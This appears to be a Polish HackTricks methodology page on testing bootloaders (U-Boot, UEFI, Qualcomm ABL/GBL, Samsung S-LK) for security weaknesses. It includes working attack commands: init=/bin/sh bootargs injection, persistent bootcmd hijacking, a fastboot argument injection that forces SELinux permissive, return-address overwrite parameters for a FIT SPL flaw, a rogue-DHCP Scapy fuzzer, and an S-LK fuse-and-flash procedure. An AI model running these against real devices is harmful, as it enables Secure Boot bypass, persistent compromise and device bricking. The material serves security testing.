# <span class="translation-source-anchor" id="bootloader-testing"></span>Testowanie bootloadera

{{#include ../../banners/hacktricks-training.md}}

Poniższe kroki są zalecane przy modyfikowaniu konfiguracji uruchamiania urządzenia i testowaniu bootloaderów, takich jak U-Boot oraz programy rozruchowe klasy UEFI. Skoncentruj się na uzyskaniu wczesnego wykonania kodu, ocenie zabezpieczeń podpisu i ochrony przed przywracaniem starszych wersji oraz nadużywaniu ścieżek odzyskiwania lub rozruchu przez sieć.

Powiązane: obejście bezpiecznego rozruchu MediaTek przez modyfikację bl2_ext:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>Szybkie sukcesy z U-Bootem i nadużywanie środowiska

1. Uzyskaj dostęp do powłoki interpretera
   - Podczas uruchamiania naciśnij znany klawisz przerywający (często dowolny klawisz, 0, spację lub właściwą dla danej płytki sekwencję „magiczną”), zanim wykona się `bootcmd`, aby przejść do wiersza poleceń U-Boota.<sup>[[1]](#references)</sup>

2. Sprawdź stan uruchamiania i zmienne
   - Przydatne polecenia:
     - `printenv` (wyświetlenie środowiska)
     - `bdinfo` (informacje o płytce, adresy pamięci)
     - `help bootm; help booti; help bootz` (obsługiwane metody uruchamiania jądra)
     - `help ext4load; help fatload; help tftpboot` (dostępne programy ładujące)

3. Zmodyfikuj argumenty rozruchowe, aby uzyskać powłokę roota
   - Dodaj `init=/bin/sh`, aby jądro uruchomiło powłokę zamiast standardowego procesu init:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Uruchom system przez sieć z serwera TFTP
   - Skonfiguruj sieć i pobierz z sieci LAN obraz jądra lub FIT:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Utrwal zmiany w środowisku
   - Jeśli pamięć środowiska nie jest zabezpieczona przed zapisem, możesz utrwalić przejętą kontrolę:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Sprawdź zmienne takie jak `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets`, które wpływają na ścieżki awaryjne. Nieprawidłowe wartości mogą umożliwiać wielokrotne przechodzenie do powłoki.

6. Sprawdź funkcje debugowania i niebezpieczne opcje
   - Szukaj: `bootdelay` > 0, wyłączonego `autoboot`, nieograniczonego dostępu do `usb start; fatload usb 0:1 ...`, możliwości użycia przez port szeregowy poleceń `loady`/`loads`, importowania `env import` z niezaufanych nośników oraz jąder i ramdysków ładowanych bez weryfikacji podpisu.

7. Testowanie obrazów i weryfikacji U-Boota
   - Jeśli platforma deklaruje bezpieczny lub weryfikowany rozruch z użyciem obrazów FIT, wypróbuj zarówno obrazy niepodpisane, jak i zmodyfikowane:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - Brak `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` lub zachowanie starszego typu `verify=n` często umożliwia uruchamianie dowolnych ładunków.
   - Nie poprzestawaj na prostym wyniku „zezwól/odmów”: najnowsze badania nad FIT wykazały, że sama ścieżka weryfikacji może stanowić powierzchnię ataku przed uwierzytelnieniem. Testuj negatywnie zewnętrznie przechowywane dane FIT (`data-offset`, `data-position`, `data-size`), wybór podpisanej konfiguracji, `loadables` oraz obsługę nakładek / `extra-conf`.
   - Jeśli masz pasujące drzewo źródłowe, `test/vboot/vboot_test.sh` pozwala szybko odtworzyć zachowanie weryfikacji FIT w środowisku U-Boot sandbox przed użyciem rzeczywistego sprzętu.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux` i przepływy rozruchowe skryptów
   - W nowoczesnych kompilacjach U-Boot polecenie `bootcmd` jest często tylko opakowaniem dla Standard Boot. Oznacza to, że zapisywalne nośniki, PXE lub pamięć flash SPI mogą stanowić rzeczywistą granicę zaufania, nawet jeśli widoczne środowisko wygląda nieszkodliwie.
   - Metoda rozruchu `extlinux` wyszukuje plik `extlinux/extlinux.conf` w katalogach `/` i `/boot`; metoda skryptowa najpierw szuka `boot.scr.uimg`, a następnie `boot.scr`. Podczas rozruchu sieciowego nazwa pliku skryptu może pochodzić z `boot_script_dhcp`.
   - Przydatne polecenia do wstępnej analizy:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Przypadki nadużyć do przetestowania: kontrolowane przez atakującego nośniki USB/SD znajdujące się wcześniej na liście `boot_targets`, zapisywalny plik `/boot/extlinux/extlinux.conf`, fałszywy serwer TFTP udostępniający `boot.scr` lub wykonywanie skryptów z pamięci SPI przez `script_offset_f`.
   - Jeśli platforma polega na weryfikacji FIT, upewnij się, że podpisywane są konfiguracje jako całość, a nie tylko poszczególne obrazy; `required-mode=all` jest bezpieczniejsze niż akceptowanie dowolnego pojedynczego wymaganego klucza.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>Zewnętrzne dane FIT kopiowane przez SPL przed weryfikacją

Przy ładowaniu FIT przez SPL nienaruszony podpis konfiguracji nie gwarantuje bezpieczeństwa metadanych zewnętrznego ładunku. U-Boot wyklucza `data-position`, `data-offset` i `data-size` z właściwości podpisanej konfiguracji. W podatnych ścieżkach `load_simple_fit()` SPL wyznacza przesunięcie źródłowe i długość kopiowania na podstawie tych pól, a następnie wywołuje `info->read()` **przed** sprawdzeniem skrótu obrazu. W rezultacie spreparowany FIT na zapisywalnym nośniku rozruchowym może nadpisać pamięć RAM bez fałszowania podpisu. Podpisana właściwość `load` zwykle określa adres docelowy, więc najpierw ustal, czy kopiowanie nadmiernej ilości danych z tego adresu może dosięgnąć stosu lub innych danych sterujących.<sup>[[15]](#references)[[16]](#references)</sup>

Prześledź rzeczywisty mechanizm ładowania i mapę pamięci danej płyty zamiast zakładać odczyt z pamięci flash: zademonstrowany mechanizm ładowania z RAM wywołał `spl_ram_load_read()` i `memcpy()`. W miejscu wywołania zanotuj `fit_offset` i każdy adres bazowy FIT dodawany przez czytnik, długość bloku używaną przez mechanizm ładujący (`spl_get_bl_len(info)`), ewentualne wyrównanie specyficzne dla forka, wynikowe `read_offset` i rozmiar transferu `size`, wskaźnik celu `src_ptr` oraz położenie zapisanego adresu powrotu. Sprawdź, czy ciągły odwzorowany obszar źródłowy obejmuje wymagany zasięg kopiowania, czy nakłada się na obszar docelowy i czy bajty w pozycji źródłowej mogą dostarczyć wskaźnik do kontrolowanych przez atakującego danych FIT. Ogólna [technika częściowego nadpisania adresu powrotu](../../binary-exploitation/stack-overflow/ret2win/) ma zastosowanie, jeśli pełny wskaźnik nie spełnia ograniczeń wyrównania mechanizmu ładującego.<sup>[[16]](#references)</sup>

W 32-bitowej kompilacji testowej AST2600 badaczy `src_ptr` miało wartość `0x80001000`, a zapisany adres powrotu z `memcpy` znajdował się pod adresem `0x902ffe24`. Użyli kompilacji upstream zmodyfikowanej za pomocą funkcji OpenBMC rozmieszczających stos i ustalających wyrównanie: czytnik RAM dodawał bazę FIT `0x10000`, a te funkcje zaokrąglały przesunięcie źródłowe w dół do granicy `ARCH_DMA_MINALIGN` (64 bajty). Przydatny wskaźnik little-endian pod adresem `0x902fffe4` oraz kopiowanie kończące się o jeden bajt wcześniej zmieniły tylko trzy najmłodsze bajty zapisanego adresu powrotu, zachowując znany zerowy starszy bajt. Upstreamowy mechanizm ładowania z RAM używa natomiast długości bloku równej jednemu bajtowi, więc wyrównanie do 64 bajtów i obejście polegające na częściowym nadpisaniu nie są ogólnymi wymaganiami SPL. Dla każdej kompilacji ponownie wyznacz adresy, długość bloku używaną przez mechanizm ładujący oraz zakres kopiowania. W poniższym pierwotnym obliczeniu `fit_offset` oznacza efektywne przesunięcie bazy FIT dodawane przez czytnik RAM, a niekoniecznie argument przekazywany do `load_simple_fit()`.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

Poprawka w wersji upstream ogranicza zarówno rozmiar surowych danych `data-size`, jak i **rozmiar transferu wyrównany do bloków** przed `info->read()`. Ścieżka nakładki przekazuje rzeczywistą pojemność bufora, natomiast inni wywołujący używają `CONFIG_SYS_BOOTM_LEN`, które stanowi jedynie luźny limit, a nie gwarancję, że w miejscu docelowym jest tyle wolnej pamięci. Oceniając fork producenta, sprawdź, czy te kontrole są obecne, i porównaj dozwolony zakres kopiowania z rzeczywistym stosem SPL i zarezerwowanymi obszarami płytki.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Powierzchnia ataku związana z rozruchem sieciowym (DHCP/PXE) i nieautoryzowanymi serwerami

9. Testowanie parametrów PXE/DHCP pod kątem błędów
   - Obsługa starszych protokołów BOOTP/DHCP w U-Boot miała problemy z bezpieczeństwem pamięci. Na przykład CVE‑2024‑42040 opisuje ujawnienie pamięci za pośrednictwem spreparowanych odpowiedzi DHCP, które mogą spowodować wysłanie bajtów z pamięci U-Boot przez sieć.<sup>[[4]](#references)</sup> Testuj ścieżki kodu DHCP/PXE, podając nadmiernie długie wartości i wartości brzegowe (opcja 67 bootfile-name, opcje producenta, pola file/servername), i obserwuj, czy występują zawieszenia lub wycieki.
   - Minimalny fragment kodu Scapy do testowania parametrów rozruchowych podczas rozruchu sieciowego:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Sprawdź również, czy pola nazw plików PXE są przekazywane do powłoki lub programu ładującego bez oczyszczania, gdy są używane w skryptach inicjowania systemu operacyjnego na dalszym etapie.

10. Testowanie wstrzykiwania poleceń przez nieautoryzowany serwer DHCP
   - Skonfiguruj nieautoryzowaną usługę DHCP/PXE i spróbuj wstrzyknąć znaki do pól nazwy pliku lub opcji, aby dotrzeć do interpreterów poleceń na dalszych etapach łańcucha rozruchowego. Dobrze sprawdzą się narzędzie pomocnicze DHCP z Metasploit, `dnsmasq` lub własne skrypty Scapy. Najpierw odizoluj sieć laboratoryjną.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>Tryby odzyskiwania w pamięci ROM układu SoC, które zastępują normalny rozruch

Wiele układów SoC udostępnia tryb „loadera” BootROM, który przyjmuje kod przez USB/UART nawet wtedy, gdy obrazy w pamięci flash są nieprawidłowe. Jeśli bezpieczny rozruch nie został zablokowany bezpiecznikami, może to umożliwić wykonanie dowolnego kodu na bardzo wczesnym etapie łańcucha.

- NXP i.MX (tryb pobierania szeregowego)
  - Narzędzia: `uuu` (mfgtools3) lub `imx-usb-loader`.
  - Przykład: `imx-usb-loader u-boot.imx` służy do przesłania i uruchomienia niestandardowego U-Boot z pamięci RAM.
- Allwinner (FEL)
  - Narzędzie: `sunxi-fel`.
  - Przykład: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` lub `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Narzędzie: `rkdeveloptool`.
  - Przykład: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin` służy do załadowania programu rozruchowego i przesłania niestandardowego U-Boot.

Sprawdź, czy bezpieczny rozruch jest zabezpieczony bezpiecznikami eFuse/OTP urządzenia. Jeśli nie, tryby pobierania BootROM często omijają wszelką weryfikację na wyższych poziomach (U-Boot, jądro, główny system plików), uruchamiając bezpośrednio ładunek pierwszego etapu z pamięci SRAM/DRAM.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>Programy rozruchowe UEFI/klasy PC: szybkie kontrole

11. Manipulowanie ESP, cofanie zmian i testowanie rejestracji kluczy
   - Zamontuj partycję systemową EFI (ESP) i sprawdź, czy zawiera komponenty programu rozruchowego: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi` oraz ścieżki do logo producenta.
   - Jeśli to możliwe, odczytaj stan Secure Boot i bazy kluczy z systemu operacyjnego:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - Jeśli platforma działa w trybie Setup Mode, akceptuje rejestrację kluczy bez uwierzytelnienia lub jest dostarczana z testowym/domyslnym kluczem Platform Key (PKfail), lokalny administrator lub osoba atakująca mająca fizyczny dostęp może zarejestrować własne KEK/db i sprawić, że Secure Boot będzie nadal wyglądał na „włączony”, mimo uruchamiania dowolnych plików binarnych EFI.<sup>[[3]](#references)</sup>
   - Spróbuj uruchomić system ze starszymi lub znanymi podatnymi, podpisanymi komponentami rozruchowymi, jeśli unieważnienia Secure Boot (dbx) nie są aktualne. Jeśli platforma nadal ufa starym shimom/menedżerom rozruchu, często można załadować własne jądro lub plik `grub.cfg` z ESP, aby uzyskać trwały dostęp.
   - W systemie Windows załatane hosty mogą nadal akceptować podatne, podpisane menedżery rozruchu, jeśli podpisujący `Microsoft Windows Production PCA 2011` nie znajduje się w bazie oprogramowania układowego `dbx`, jak zaobserwowano w przypadku BlackX.<sup>[[13]](#references)[[14]](#references)</sup> Obejście w stylu Baton Drop może zarejestrować MOK atakującego; legalny shim może następnie podczas kolejnych rozruchów załadować ładunek EFI podpisany tym kluczem.<sup>[[12]](#references)[[13]](#references)</sup> Późniejsze unieważnienie starego podpisującego Windows nie usuwa zarejestrowanego MOK, dlatego ścieżka oparta na shimie może pozostać trwała, jeśli ten shim nadal jest zaufany.<sup>[[12]](#references)</sup>
   - Przed przetestowaniem tej ścieżki cofania zmian na autoryzowanej maszynie UEFI sprawdź **efektywny stan unieważnień w oprogramowaniu układowym**, a nie tylko historię aktualizacji systemu Windows.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft udostępnia tę kontrolę tylko do odczytu w podwyższonym poziomie uprawnień PowerShell dla podpisującego 2011 w `dbx`:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     Wynik `False` to tylko wskazówka: potwierdź obecność konkretnego podpisanego komponentu rozruchowego i innych unieważnień w laboratorium, w którym można przywrócić stan systemu.<sup>[[12]](#references)[[14]](#references)</sup> Oczekująca aktualizacja rejestru ani wygasły certyfikat podpisywania nie są równoznaczne z ukończonym unieważnieniem w `dbx`.<sup>[[13]](#references)[[14]](#references)</sup>

12. Testowanie nieaktualnych unieważnień shim / SBAT / dbx
   - Stare shimy podpisane przez Microsoft i forki producentów mogą nadal stanowić ścieżkę do bootkita w stylu BYOVD, jeśli unieważnienia są nieaktualne. W odizolowanym laboratorium umieść historycznie podatny shim na ESP i spróbuj uruchomić łańcuchowo własny plik `grubx64.efi` lub jądro.<sup>[[11]](#references)</sup>
   - Szybka wstępna analiza:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - Jeśli shim nadal się uruchamia, mimo że znajduje się na liście unieważnień, oprogramowanie układowe/system operacyjny ma nieaktualne aktualizacje `dbx` albo ufa forkowi programu ładującego, który nigdy nie otrzymał zabezpieczeń SBAT z wersji nadrzędnej.

13. Błędy parsowania logo rozruchowego (klasa LogoFAIL)
   - W oprogramowaniu układowym kilku producentów OEM/IBV występowały podatności związane z parsowaniem obrazów w DXE, które przetwarza logo rozruchowe. Jeśli osoba atakująca może umieścić spreparowany obraz na ESP w ścieżce właściwej dla producenta (np. `\EFI\<vendor>\logo\*.bmp`) i ponownie uruchomić komputer, możliwe jest wykonanie kodu na wczesnym etapie rozruchu, nawet gdy Secure Boot jest włączony. Sprawdź, czy platforma akceptuje logo dostarczone przez użytkownika i czy te ścieżki są zapisywalne z poziomu systemu operacyjnego.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Luki w zaufaniu ABL + GBL w Androidzie/Qualcomm (Android 16)

Na urządzeniach z Androidem 16, które używają ABL firmy Qualcomm do ładowania **ogólnej biblioteki programu rozruchowego (GBL)**, sprawdź, czy ABL **uwierzytelnia** aplikację UEFI ładowaną z partycji `efisp`. Jeśli ABL sprawdza jedynie **obecność** aplikacji UEFI i nie weryfikuje podpisów, możliwość zapisu do `efisp` oznacza **wykonywanie niepodpisanego kodu przed uruchomieniem systemu operacyjnego** podczas rozruchu.<sup>[[6]](#references)[[7]](#references)</sup>

Praktyczne kontrole i ścieżki nadużyć:

- **prymityw zapisu efisp**: Potrzebny jest sposób na zapisanie niestandardowej aplikacji UEFI w `efisp` (usługa root/uprzywilejowana, błąd aplikacji OEM, ścieżka odzyskiwania/fastboot). Bez tego luka w ładowaniu GBL nie jest bezpośrednio dostępna.<sup>[[6]](#references)</sup>
- **wstrzykiwanie argumentów fastboot OEM** (błąd ABL): Niektóre kompilacje akceptują dodatkowe tokeny w `fastboot oem set-gpu-preemption` i dołączają je do wiersza poleceń jądra. Można to wykorzystać do wymuszenia permisywnego trybu SELinux, umożliwiając zapis do chronionych partycji:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  Jeśli urządzenie jest załatane, polecenie powinno odrzucać dodatkowe argumenty.<sup>[[5]](#references)[[6]](#references)</sup>
- **Odblokowanie bootloadera za pomocą trwałych flag**: Ładunek na etapie rozruchu może zmienić trwałe flagi odblokowania (np. `is_unlocked=1`, `is_unlocked_critical=1`), aby zasymulować `fastboot oem unlock` bez kontroli serwera OEM/zgody. Zmiana ta utrzymuje się po ponownym uruchomieniu.<sup>[[6]](#references)</sup>

Uwagi dotyczące obrony i wstępnej analizy:

- Sprawdź, czy ABL weryfikuje podpis ładunku GBL/UEFI z `efisp`. Jeśli nie, traktuj `efisp` jako powierzchnię wysokiego ryzyka umożliwiającą trwałe utrzymanie dostępu.
- Sprawdź, czy procedury obsługi fastboot OEM w ABL zostały załatane, tak aby **weryfikować liczbę argumentów** i odrzucać dodatkowe tokeny.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Nadpisanie skompresowanego callbacku pobierania w Samsung S-LK i przepalanie KEY2

PoC S-LK implementuje tę lokalną ścieżkę USB dla Exynos `s5e8825` i `s5e9925`; sama nazwa modelu nie wystarcza do potwierdzenia zgodności.<sup>[[17]](#references)</sup> Przygotowuje loader za pośrednictwem protokołu pobierania Odin, przesuwa dane wyjściowe skompresowanego pobierania do momentu, gdy dostępny staje się callback odpowiedzi USB, i zastępuje ten callback wskaźnikiem do przygotowanego kodu.<sup>[[19]](#references)</sup> Mechanizm rozpoznawania wyznacza callback, układ bufora, procedury blokowego wejścia/wyjścia i mapowanie wykonywalne na podstawie dostarczonego obrazu LK oraz odrzuca nieoczekiwane układy, ale nie może potwierdzić, że urządzenie używa właśnie tego obrazu.<sup>[[18]](#references)</sup> W przeciwieństwie do ścieżki pobierania BootROM bez przepalonych bezpieczników, to podejście najpierw uzyskuje wykonanie kodu wewnątrz uruchomionego bootloadera, a następnie zmienia jego stan zaufania.<sup>[[19]](#references)[[21]](#references)</sup>

Użyj zgodnego archiwum standardowego bootloadera i pliku PIT urządzenia oraz materiału do podpisywania wymaganego przez `sign_bl.py`.<sup>[[20]](#references)</sup> Narzędzie podpisujące sprawdza zgodność identyfikatora produktu BL/PIT i rozmiarów partycji przed zapisaniem ponownie podpisanych danych wyjściowych.<sup>[[20]](#references)</sup> Przed użyciem procedury podpisywania skompiluj za pomocą Cargo repozytoryjne narzędzie do ponownego podpisywania Androida napisane w Rust.<sup>[[17]](#references)</sup> Skrypt kompilacji uruchamia mechanizm rozpoznawania przesunięć i przygotowuje bootloader oraz PIT dla loadera; nie używaj ponownie przesunięć ani pakietu z innej kompilacji.<sup>[[22]](#references)</sup> Przy dostępie przez libusb do telefonu w trybie Odin udokumentowana procedura wygląda następująco:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

Loader weryfikuje pakiet i mapowania PIT, wywołuje usługę OTP, aby zapisać i aktywować Secure Boot KEY2, a następnie zapisuje obrazy bootloadera i PIT za pomocą procedur blokowego wejścia/wyjścia LK, sprawdzając sumy skrótów odczytanych danych.<sup>[[21]](#references)</sup> **Przepalenie bezpiecznika następuje przed zapisem**: późniejszy błąd zapisu może pozostawić zmieniony stan zaufania bez kompletnego, zgodnego zestawu obrazów.<sup>[[21]](#references)</sup> Traktuj to jako operację na łańcuchu rozruchowym, w przypadku której istotna jest możliwość odzyskania urządzenia, a nie jako uniwersalną metodę odblokowywania innych platform Samsung.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Ostrzeżenie dotyczące sprzętu

Zachowaj ostrożność podczas interakcji z pamięcią flash SPI/NAND na wczesnym etapie rozruchu (np. uziemiania pinów w celu ominięcia odczytu) i zawsze zapoznaj się z dokumentacją układu pamięci flash. Zwarcia wykonane w niewłaściwym momencie mogą uszkodzić urządzenie lub programator.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Uwagi i dodatkowe wskazówki

- Wypróbuj `env export -t ${loadaddr}` i `env import -t ${loadaddr}`, aby przenosić bloki środowiska między pamięcią RAM a pamięcią masową; niektóre platformy pozwalają importować środowisko z nośników wymiennych bez uwierzytelniania.
- W systemach opartych na Linuksie, które uruchamiają się przez `extlinux.conf`, do utrwalenia zmian często wystarczy zmodyfikować wiersz `APPEND` (aby wstrzyknąć `init=/bin/sh` lub `rd.break`) na partycji rozruchowej, jeśli nie są wymuszane kontrole podpisu.
- Jeśli urządzenie docelowe korzysta z aktualizacji z dwoma slotami / A/B, zapoznaj się z technikami przeciwdziałania przywracaniu starszej wersji i rozjechaniu slotów w [przeglądzie analizy oprogramowania układowego](README.md), aby nie przeoczyć luk w zaufaniu dotyczących wyłącznie aktualizatora, występujących poza samym programem rozruchowym.
- Jeśli środowisko użytkownika udostępnia `fw_printenv/fw_setenv`, sprawdź, czy `/etc/fw_env.config` odpowiada rzeczywistemu miejscu przechowywania zmiennych środowiskowych. Błędnie skonfigurowane przesunięcia mogą spowodować odczyt lub zapis w niewłaściwym obszarze MTD.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Metodyka testowania bezpieczeństwa oprogramowania układowego](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [Odkrycie LogoFAIL: zagrożenia związane z analizowaniem obrazów podczas uruchamiania systemu](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: niezaufane klucze platformy podważają bezpieczeństwo rozruchu w ekosystemie UEFI](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [Szczegóły CVE-2024-42040](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Wyprzedzając atak: odblokowanie urządzenia Xiaomi za pomocą dwóch niezabezpieczonych ciągów znaków](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Exploit Qualcomm Snapdragon 8 Elite GBL pozwala atakującym odblokować programy rozruchowe](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Architektura Generic Bootloader (GBL)](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: poprawka propagacji niezaufanych danych wejściowych do wiersza poleceń jądra](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: dodanie kontroli polecenia set-hw-fence-value](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Niezdolny do rozruchu: jak złamać weryfikację podpisu FIT w U-Boot](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Informacja o podatności VU#616257 — podpisane przez Microsoft programy rozruchowe UEFI shim podatne na obejście Secure Boot](https://kb.cert.org/vuls/id/616257)
- [12] [Zestaw startowy BlackLotus UEFI: mit potwierdzony](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: zestaw startowy UEFI podobny do BlackLotus](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Jak zarządzać unieważnieniami Windows Boot Managera w związku ze zmianami Secure Boot](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [Poprawka U-Boot: ograniczenie rozmiaru danych zewnętrznych przed ich odczytem](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Ukryte beneFIT-y: obejście weryfikacji podpisu w U-Boot SPL](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: ładowanie niepodpisanego kodu do S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [Mechanizm rozpoznawania przesunięć platformy S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [Program ładujący Odin i sterownik bezpieczników S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [Program rozruchowy S-LK i proces podpisywania PIT](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [Ładunek programu ładującego S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [Skrypt kompilacji programu ładującego S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
